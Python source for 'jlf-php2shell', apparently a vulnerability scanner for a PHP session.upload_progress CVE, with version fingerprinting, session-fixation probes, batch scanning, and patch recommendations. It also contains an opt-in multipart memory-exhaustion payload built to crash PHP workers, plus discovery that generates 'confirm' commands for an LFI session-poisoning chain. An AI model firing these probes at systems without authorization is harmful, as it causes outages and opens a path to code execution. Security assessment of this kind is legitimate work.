from __future__ import annotations

import concurrent.futures as cf
import hashlib
import json
import re
import time
import uuid
from pathlib import Path
from typing import Any, Callable

from . import __version__
from .audit import AuditLogger
from .http_client import HttpClient
from .models import FIX_FLOORS, parse_version, version_status
from .netpolicy import PolicyError, Scope, normalize_url
from .store import Store
from .targets import select_working_url, url_origin
import shlex

Verdicts = ("VULNERABLE", "LIKELY_VULNERABLE", "PATCHED", "NOT_APPLICABLE", "UNKNOWN", "ERROR")


def _multipart(parts: list[tuple[str, str | None, bytes]], boundary: str) -> bytes:
    out = bytearray()
    for name, filename, data in parts:
        out += f"--{boundary}\r\n".encode("latin-1")
        if filename is not None:
            out += (f'Content-Disposition: form-data; name="{name}"; filename="{filename}"\r\n'
                    "Content-Type: application/octet-stream\r\n\r\n").encode("latin-1")
        else:
            out += f'Content-Disposition: form-data; name="{name}"\r\n\r\n'.encode("latin-1")
        out += data + b"\r\n"
    out += f"--{boundary}--\r\n".encode("latin-1")
    return bytes(out)


def _build_client(timeout: float, insecure: bool, proxy: str | None, scope: Scope | None,
                  allow_private: bool, follow_redirects: bool, headers: dict[str, str] | None,
                  user_agent: str = "", delay: float = 0.0) -> HttpClient:
    return HttpClient(
        timeout=timeout, insecure=insecure, proxy=proxy, scope=scope,
        allow_private=allow_private,
        redirect_mode="same-host" if follow_redirects else "off",
        max_redirects=3, extra_headers=headers or {}, user_agent=user_agent, delay=delay)


def run_active_oom(url: str, *,
                   oom_mb: int = 2, timeout: float = 15.0,
                   allow_private: bool = False, client: HttpClient | None = None) -> dict[str, Any]:
    """Tier 4 active OOM differential. Only called when operator explicitly enables active_oom."""
    oom_mb = max(1, min(int(oom_mb), 32))
    own_client = client is None
    c = client or HttpClient(timeout=timeout, allow_private=allow_private)
    try:
        base = c.request("GET", url, timeout=timeout)
        nested = "a" + "[x]" * 60
        # Keep field count below PHP's default max_input_vars=1000 and scale per-field
        # value size so the target memory_limit is actually reached.
        n_parts = min(900, max(200, (oom_mb * 1024 * 1024) // 4096))
        target_raw = oom_mb * 1024 * 1024
        overhead = n_parts * (len(nested) + 64)
        value_len = max(1024, min(131072, (target_raw - overhead) // n_parts))
        val_bytes = b"A" * value_len
        chunk = b"".join(
            (f'--JLFoom\r\nContent-Disposition: form-data; name="{nested}{i}"\r\n\r\n'
             ).encode("latin-1") + val_bytes + b"\r\n"
            for i in range(n_parts))
        oom_body = chunk + b"--JLFoom--\r\n"
        hdrs = {"Content-Type": "multipart/form-data; boundary=JLFoom"}
        t0 = time.monotonic()
        r = c.request("POST", url, headers=hdrs, body=oom_body, timeout=max(timeout, 15.0))
        post_time_ms = (time.monotonic() - t0) * 1000.0
        post = c.request("GET", url, timeout=timeout)

        body_text = r.text[:65536]
        if r.status == 413 or "post_max_size" in body_text:
            behavior = "rejected_by_request_size_limit"
            vulnerable_signal = False
        elif r.status == 0:
            behavior = "connection_reset_or_timeout"
            vulnerable_signal = True
        elif r.status == 502:
            behavior = "http_502_upstream_failure"
            vulnerable_signal = True
        elif r.status == 500 and len(r.body) == 0:
            behavior = "empty_http_500"
            vulnerable_signal = True
        elif r.status == 500 and "Allowed memory size" in body_text:
            behavior = "graceful_memory_limit_message"
            vulnerable_signal = False
        elif r.status == base.status:
            behavior = "same_as_baseline"
            vulnerable_signal = False
        else:
            behavior = f"http_{r.status}"
            vulnerable_signal = False

        recovered = post.status > 0 and post.status < 500
        return {
            "tested": True,
            "oom_body_bytes": len(oom_body),
            "baseline_status": base.status,
            "probe_status": r.status,
            "post_probe_status": post.status,
            "post_time_ms": round(post_time_ms, 1),
            "behavior": behavior,
            "crash_signal": vulnerable_signal,
            "worker_recovered": recovered,
            "note": ("Crash differential observed - treat as strong signal, but verify exact package "
                     "build (low memory_limit can cause false positives on patched PHP)."
                     if vulnerable_signal else
                     "No differential worker-crash signal observed; this does NOT prove patched when "
                     "memory_limit was not reached or post_max_size/WAF rejected the body."),
        }
    finally:
        if own_client:
            c.close()


def scan_target(url: str, *, timeout: float = 10.0, allow_private: bool = False,
                scope: Scope | None = None, active_oom: bool = False,
                oom_mb: int = 2, session_marker_check: bool = False,
                path_override: str | None = None,
                discovery: bool = False, discovery_max: int = 30,
                discovery_posts: int = 8,
                insecure: bool = False, proxy: str | None = None,
                follow_redirects: bool = False, headers: dict[str, str] | None = None,
                user_agent: str = "", delay: float = 0.0,
                audit: AuditLogger | None = None) -> dict[str, Any]:
    norm = normalize_url(url)
    result: dict[str, Any] = {
        "tool": "jlf-php2shell",
        "tool_version": __version__,
        "scanned_at": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "input": url,
        "target": norm,
        "scheme_fallback_used": False,
        "attack_surface": {},
        "suggested_commands": {},
        "cve_verdict": "UNKNOWN",
        "confidence": "LOW",
        "version": None,
        "version_source": None,
        "sapi_hint": None,
        "caveats": [],
        "primitives": {
            "upload_progress_reachable": False,
            "session_cookie_on_multipart": False,
            "session_fixation_post_body": False,
            "session_write_reflected": None,
        },
        "active_oom": {"tested": False},
        "chain_a_surface": {},
        "recommendation": "",
        "error": None,
        "http_request_count": 0,
        "max_request_body_bytes": 0,
    }

    client = _build_client(timeout, insecure, proxy, scope, allow_private,
                           follow_redirects, headers, user_agent, delay)
    try:
        try:
            rt_url = norm
            if "://" not in (url or ""):
                working, fb = select_working_url(client, url)
                rt_url = working
                result["scheme_fallback_used"] = fb
            if path_override:
                rt_url = url_origin(rt_url) + (path_override if path_override.startswith("/") else "/" + path_override)
            result["target"] = rt_url
            # Tier 1: version fingerprint (1 GET)
            r1 = client.request("GET", rt_url)
            if r1.policy_blocked or r1.status == 0 and r1.error is None:
                result["cve_verdict"] = "ERROR"
                result["error"] = "request blocked or failed"
                return result
            version = None
            source = None
            for hname, label in (("x-powered-by", "x-powered-by"), ("server", "server-header")):
                m_val = re.search(r"PHP/(\d+\.\d+\.\d+)", r1.header(hname))
                if m_val and version is None:
                    version = m_val.group(1)
                    source = label
            if version is None and r1.body:
                bm = re.search(rb"PHP/(\d+\.\d+\.\d+)", r1.body[:262144])
                if bm:
                    version = bm.group(1).decode()
                    source = "body"
            result["version"] = version
            result["version_source"] = source
            server_hdr = r1.header("server").lower()
            xpb = r1.header("x-powered-by").lower()
            if "cgi" in xpb or "fpm" in xpb:
                result["sapi_hint"] = "fpm/cgi (from X-Powered-By)"
            elif "apache" in server_hdr and "php" in (xpb or server_hdr):
                result["sapi_hint"] = "apache (mod_php or fpm via proxy)"
            elif "nginx" in server_hdr:
                result["sapi_hint"] = "nginx (likely php-fpm, unconfirmed)"

            if result["version"] is None and r1.status == 0:
                result["cve_verdict"] = "ERROR"
                result["error"] = r1.error or "connection failed on baseline GET"
                return result

            # Tier 2: upload_progress reachability + POST-body session fixation (small bodies, NO PHP code)
            b1 = "JLFB" + uuid.uuid4().hex[:10]
            body1 = _multipart([
                ("PHP_SESSION_UPLOAD_PROGRESS", None, b"jlfcheck"),
                ("file", "probe.txt", b"X"),
            ], b1)
            p1 = client.request("POST", rt_url, body=body1,
                                headers={"Content-Type": f"multipart/form-data; boundary={b1}"})
            sc1 = p1.header("set-cookie")
            cookie_issued = "phpsessid" in sc1.lower()
            result["primitives"]["session_cookie_on_multipart"] = cookie_issued
            # Strict definition: multipart upload_progress probe counts as reachable when
            # PHP actually starts/uses a session (issues PHPSESSID cookie).
            result["primitives"]["upload_progress_reachable"] = cookie_issued

            sid2 = "jlf" + uuid.uuid4().hex[:23]
            b2 = "JLFF" + uuid.uuid4().hex[:10]
            body2 = _multipart([
                ("PHPSESSID", None, sid2.encode()),
                ("PHP_SESSION_UPLOAD_PROGRESS", None, b"jlfcheck"),
                ("file", "probe.txt", b"X"),
            ], b2)
            p2 = client.request("POST", rt_url, body=body2,
                                headers={"Content-Type": f"multipart/form-data; boundary={b2}"})
            sc2 = p2.header("set-cookie")
            fixation = sid2 in sc2
            result["primitives"]["session_fixation_post_body"] = fixation

            # Optional Tier 3: non-code marker reflection (only when reachable; low information value)
            if session_marker_check and result["primitives"]["upload_progress_reachable"]:
                marker = "JLFPROBE" + uuid.uuid4().hex[:10]
                sid3 = "jlf" + uuid.uuid4().hex[:23]
                b3 = "JLFW" + uuid.uuid4().hex[:10]
                body3 = _multipart([
                    ("PHP_SESSION_UPLOAD_PROGRESS", None, b"x"),
                    ("file", marker + ".txt", b"Z"),
                ], b3)
                client.request("POST", rt_url, body=body3, headers={
                    "Content-Type": f"multipart/form-data; boundary={b3}",
                    "Cookie": f"PHPSESSID={sid3}",
                })
                g3 = client.request("GET", rt_url, headers={"Cookie": f"PHPSESSID={sid3}"})
                reflected = marker.encode() in g3.body
                result["primitives"]["session_write_reflected"] = reflected
                result["caveats"].append(
                    "session_write_reflected=False does NOT prove filename injection failed - "
                    "most applications do not print session contents in HTTP responses.")
        except PolicyError as exc:
            result["cve_verdict"] = "ERROR"
            result["error"] = f"policy blocked: {exc}"
            result["http_request_count"] = client.requests_sent
            return result

        # Optional active OOM tier (opt-in via active_oom=True)
        if active_oom:
            result["active_oom"] = run_active_oom(
                norm, oom_mb=oom_mb, timeout=max(timeout, 15.0), client=client)
            if audit is not None:
                audit.log("active_oom_probe", target=norm,
                          summary={k: result["active_oom"][k] for k in ("behavior", "crash_signal", "probe_status")})

        vt = parse_version(version or "")
        vs = version_status(vt)
        up = result["primitives"]["upload_progress_reachable"]
        fix = result["primitives"]["session_fixation_post_body"]
        oom_hit = bool(result["active_oom"].get("crash_signal"))

        if oom_hit:
            result["cve_verdict"] = "VULNERABLE"
            result["confidence"] = "HIGH"
        elif vs == "patched":
            result["cve_verdict"] = "PATCHED"
            result["confidence"] = "HIGH"
            result["caveats"].append(
                "PHP runtime version is above the CVE fix floor. upload_progress remaining reachable is normal and expected.")
        elif vs == "not_applicable_pre_5_4":
            result["cve_verdict"] = "NOT_APPLICABLE"
            result["confidence"] = "HIGH"
        elif vs in ("vulnerable_range", "eol_unpatched"):
            result["cve_verdict"] = "VULNERABLE"
            result["confidence"] = "HIGH" if (up or fix) else "MEDIUM"
            if vs == "eol_unpatched":
                result["caveats"].append("PHP branch is EOL and will never receive an official patch; upload_progress present since 5.4.0.")
            if "debian" in server_hdr or "ubuntu" in server_hdr:
                result["caveats"].append(
                    "Debian/Ubuntu banner detected: distro security backports can fix the CVE without changing "
                    "the PHP version number. Verify installed package changelog/build before reporting as exploitable.")
            if not up and not fix:
                result["caveats"].append(
                    "This endpoint did not set a session cookie on multipart POST. Note: session.upload_progress runs "
                    "before script execution and can still write session files even on PHP scripts that do NOT call "
                    "session_start() (verified on PHP 8.2.32). `confirm` auto-discovers working writer endpoints.")
        else:  # version unknown
            if fix:
                result["cve_verdict"] = "LIKELY_VULNERABLE"
                result["confidence"] = "MEDIUM"
                result["caveats"].append(
                    "PHP version hidden, but server accepted PHPSESSID from POST body and echoed it in Set-Cookie "
                    "(pre-fix session-fixation behavior).")
            elif up:
                result["cve_verdict"] = "UNKNOWN"
                result["confidence"] = "LOW"
                result["caveats"].append(
                    "upload_progress/session cookie reachable, but PHP version hidden. Patched PHP also runs "
                    "upload_progress - reachability ALONE is not proof of CVE vulnerability. Use authorized `confirm` "
                    "for code-execution impact or package version verification.")
            else:
                result["cve_verdict"] = "UNKNOWN"
                result["confidence"] = "LOW"
                if r1.status in (301, 302, 303, 307, 308):
                    result["caveats"].append(f"Endpoint returned HTTP {r1.status} redirect; try final path via --path or --follow-redirects.")

        # Chain A surface is reported SEPARATELY from CVE patch status (independent condition).
        result["chain_a_surface"] = {
            "cve_patch_dependent": False,
            "upload_progress_observed": up,
            "note": ("Classic upload_progress filename session-poisoning + app LFI depends on "
                     "session.upload_progress.cleanup=Off (PHP default is On) and an LFI sink - "
                     "it is NOT fixed by the CVE patch alone. `confirm` tests this safely on authorized scope."),
        }

        if vs in ("vulnerable_range", "eol_unpatched"):
            floor = FIX_FLOORS.get(vt[:2]) if vt else None
            result["recommendation"] = (f"Upgrade PHP to {'/'.join('.'.join(map(str, f)) for f in [floor] if f)}+ "
                                        if floor else "Upgrade to a supported patched PHP branch (8.2.35+, 8.3.36+, 8.4.27+, 8.5.12+) and restart workers.")
        elif vs == "patched":
            result["recommendation"] = "PHP CVE patch floor met for upstream versions. Confirm restart of all PHP-FPM/Apache workers."
        else:
            result["recommendation"] = "Identify exact PHP package build on host; consider session.upload_progress.enabled=Off where unused."

        if discovery:
            try:
                from .discover import discover_attack_surface
                surf = discover_attack_surface(client, rt_url, max_endpoints=discovery_max,
                                               max_post_probes=discovery_posts)
                result["attack_surface"] = surf
                priv_flag = " --allow-private" if allow_private else ""
                cmds = []
                for tpl in surf.get("lfi_candidates", [])[:3]:
                    cmds.append(f"python3 -m jlf_php2shell confirm -u {shlex.quote(rt_url)} --lfi-url {shlex.quote(tpl)}{priv_flag}")
                if not cmds and surf.get("writer_endpoint_candidates"):
                    w0 = shlex.quote(surf["writer_endpoint_candidates"][0])
                    cmds.append(f"python3 -m jlf_php2shell confirm -u {w0}{priv_flag}  # auto-discovery mode")
                result["suggested_commands"] = {"confirm": cmds}
            except Exception as exc:
                result["attack_surface"] = {"error": f"discovery partial failure: {exc}"}

        result["http_request_count"] = client.requests_sent
        result["max_request_body_bytes"] = client.max_body_bytes_sent
        return result
    finally:
        client.close()


def _opts_hash(kwargs: dict[str, Any]) -> str:
    keys = ("timeout", "path_override", "active_oom", "oom_mb", "session_marker_check",
            "discovery", "discovery_max", "discovery_posts")
    subset = {k: kwargs.get(k) for k in keys}
    return hashlib.sha256(json.dumps(subset, sort_keys=True).encode()).hexdigest()[:20]


def scan_batch(urls: list[str], *, threads: int = 10, db_path: str | None = None,
               resume: bool = False, resume_max_age_hours: float = 24.0,
               progress: Callable[[int, int, dict[str, Any]], None] | None = None,
               **kwargs: Any) -> list[dict[str, Any]]:
    seen: set[str] = set()
    unique: list[str] = []
    for u in urls:
        n = normalize_url(u)
        if n not in seen:
            seen.add(n)
            unique.append(n)
    if not unique:
        return []
    threads = max(1, min(int(threads), 100))
    store = Store(db_path) if db_path else None
    oh = _opts_hash(kwargs)

    if resume and store is not None:
        pending: list[str] = []
        preloaded: list[dict[str, Any] | None] = []
        for u in unique:
            cached = store.get_scan(u, oh, max_age_s=resume_max_age_hours * 3600.0)
            if cached is not None:
                preloaded.append(cached)
            else:
                preloaded.append(None)
                pending.append(u)
    else:
        pending = list(unique)
        preloaded = [None] * len(unique)

    out_map: dict[str, dict[str, Any]] = {}
    total = len(unique)
    done = 0
    for u, pre in zip(unique, preloaded):
        if pre is not None:
            out_map[u] = pre

    def _one(u: str) -> dict[str, Any]:
        return scan_target(u, **kwargs)

    if pending:
        with cf.ThreadPoolExecutor(max_workers=threads) as pool:
            futs = {pool.submit(_one, u): u for u in pending}
            for fut in cf.as_completed(futs):
                u = futs[fut]
                try:
                    r = fut.result()
                except Exception as exc:
                    r = {"target": u, "cve_verdict": "ERROR", "confidence": "LOW",
                         "error": f"{type(exc).__name__}: {exc}", "version": None,
                         "primitives": {}, "caveats": []}
                out_map[u] = r
                if store is not None:
                    store.save_scan(u, oh, r)
                done += 1
                if progress is not None:
                    progress(done, total, r)

    return [out_map[u] for u in unique]
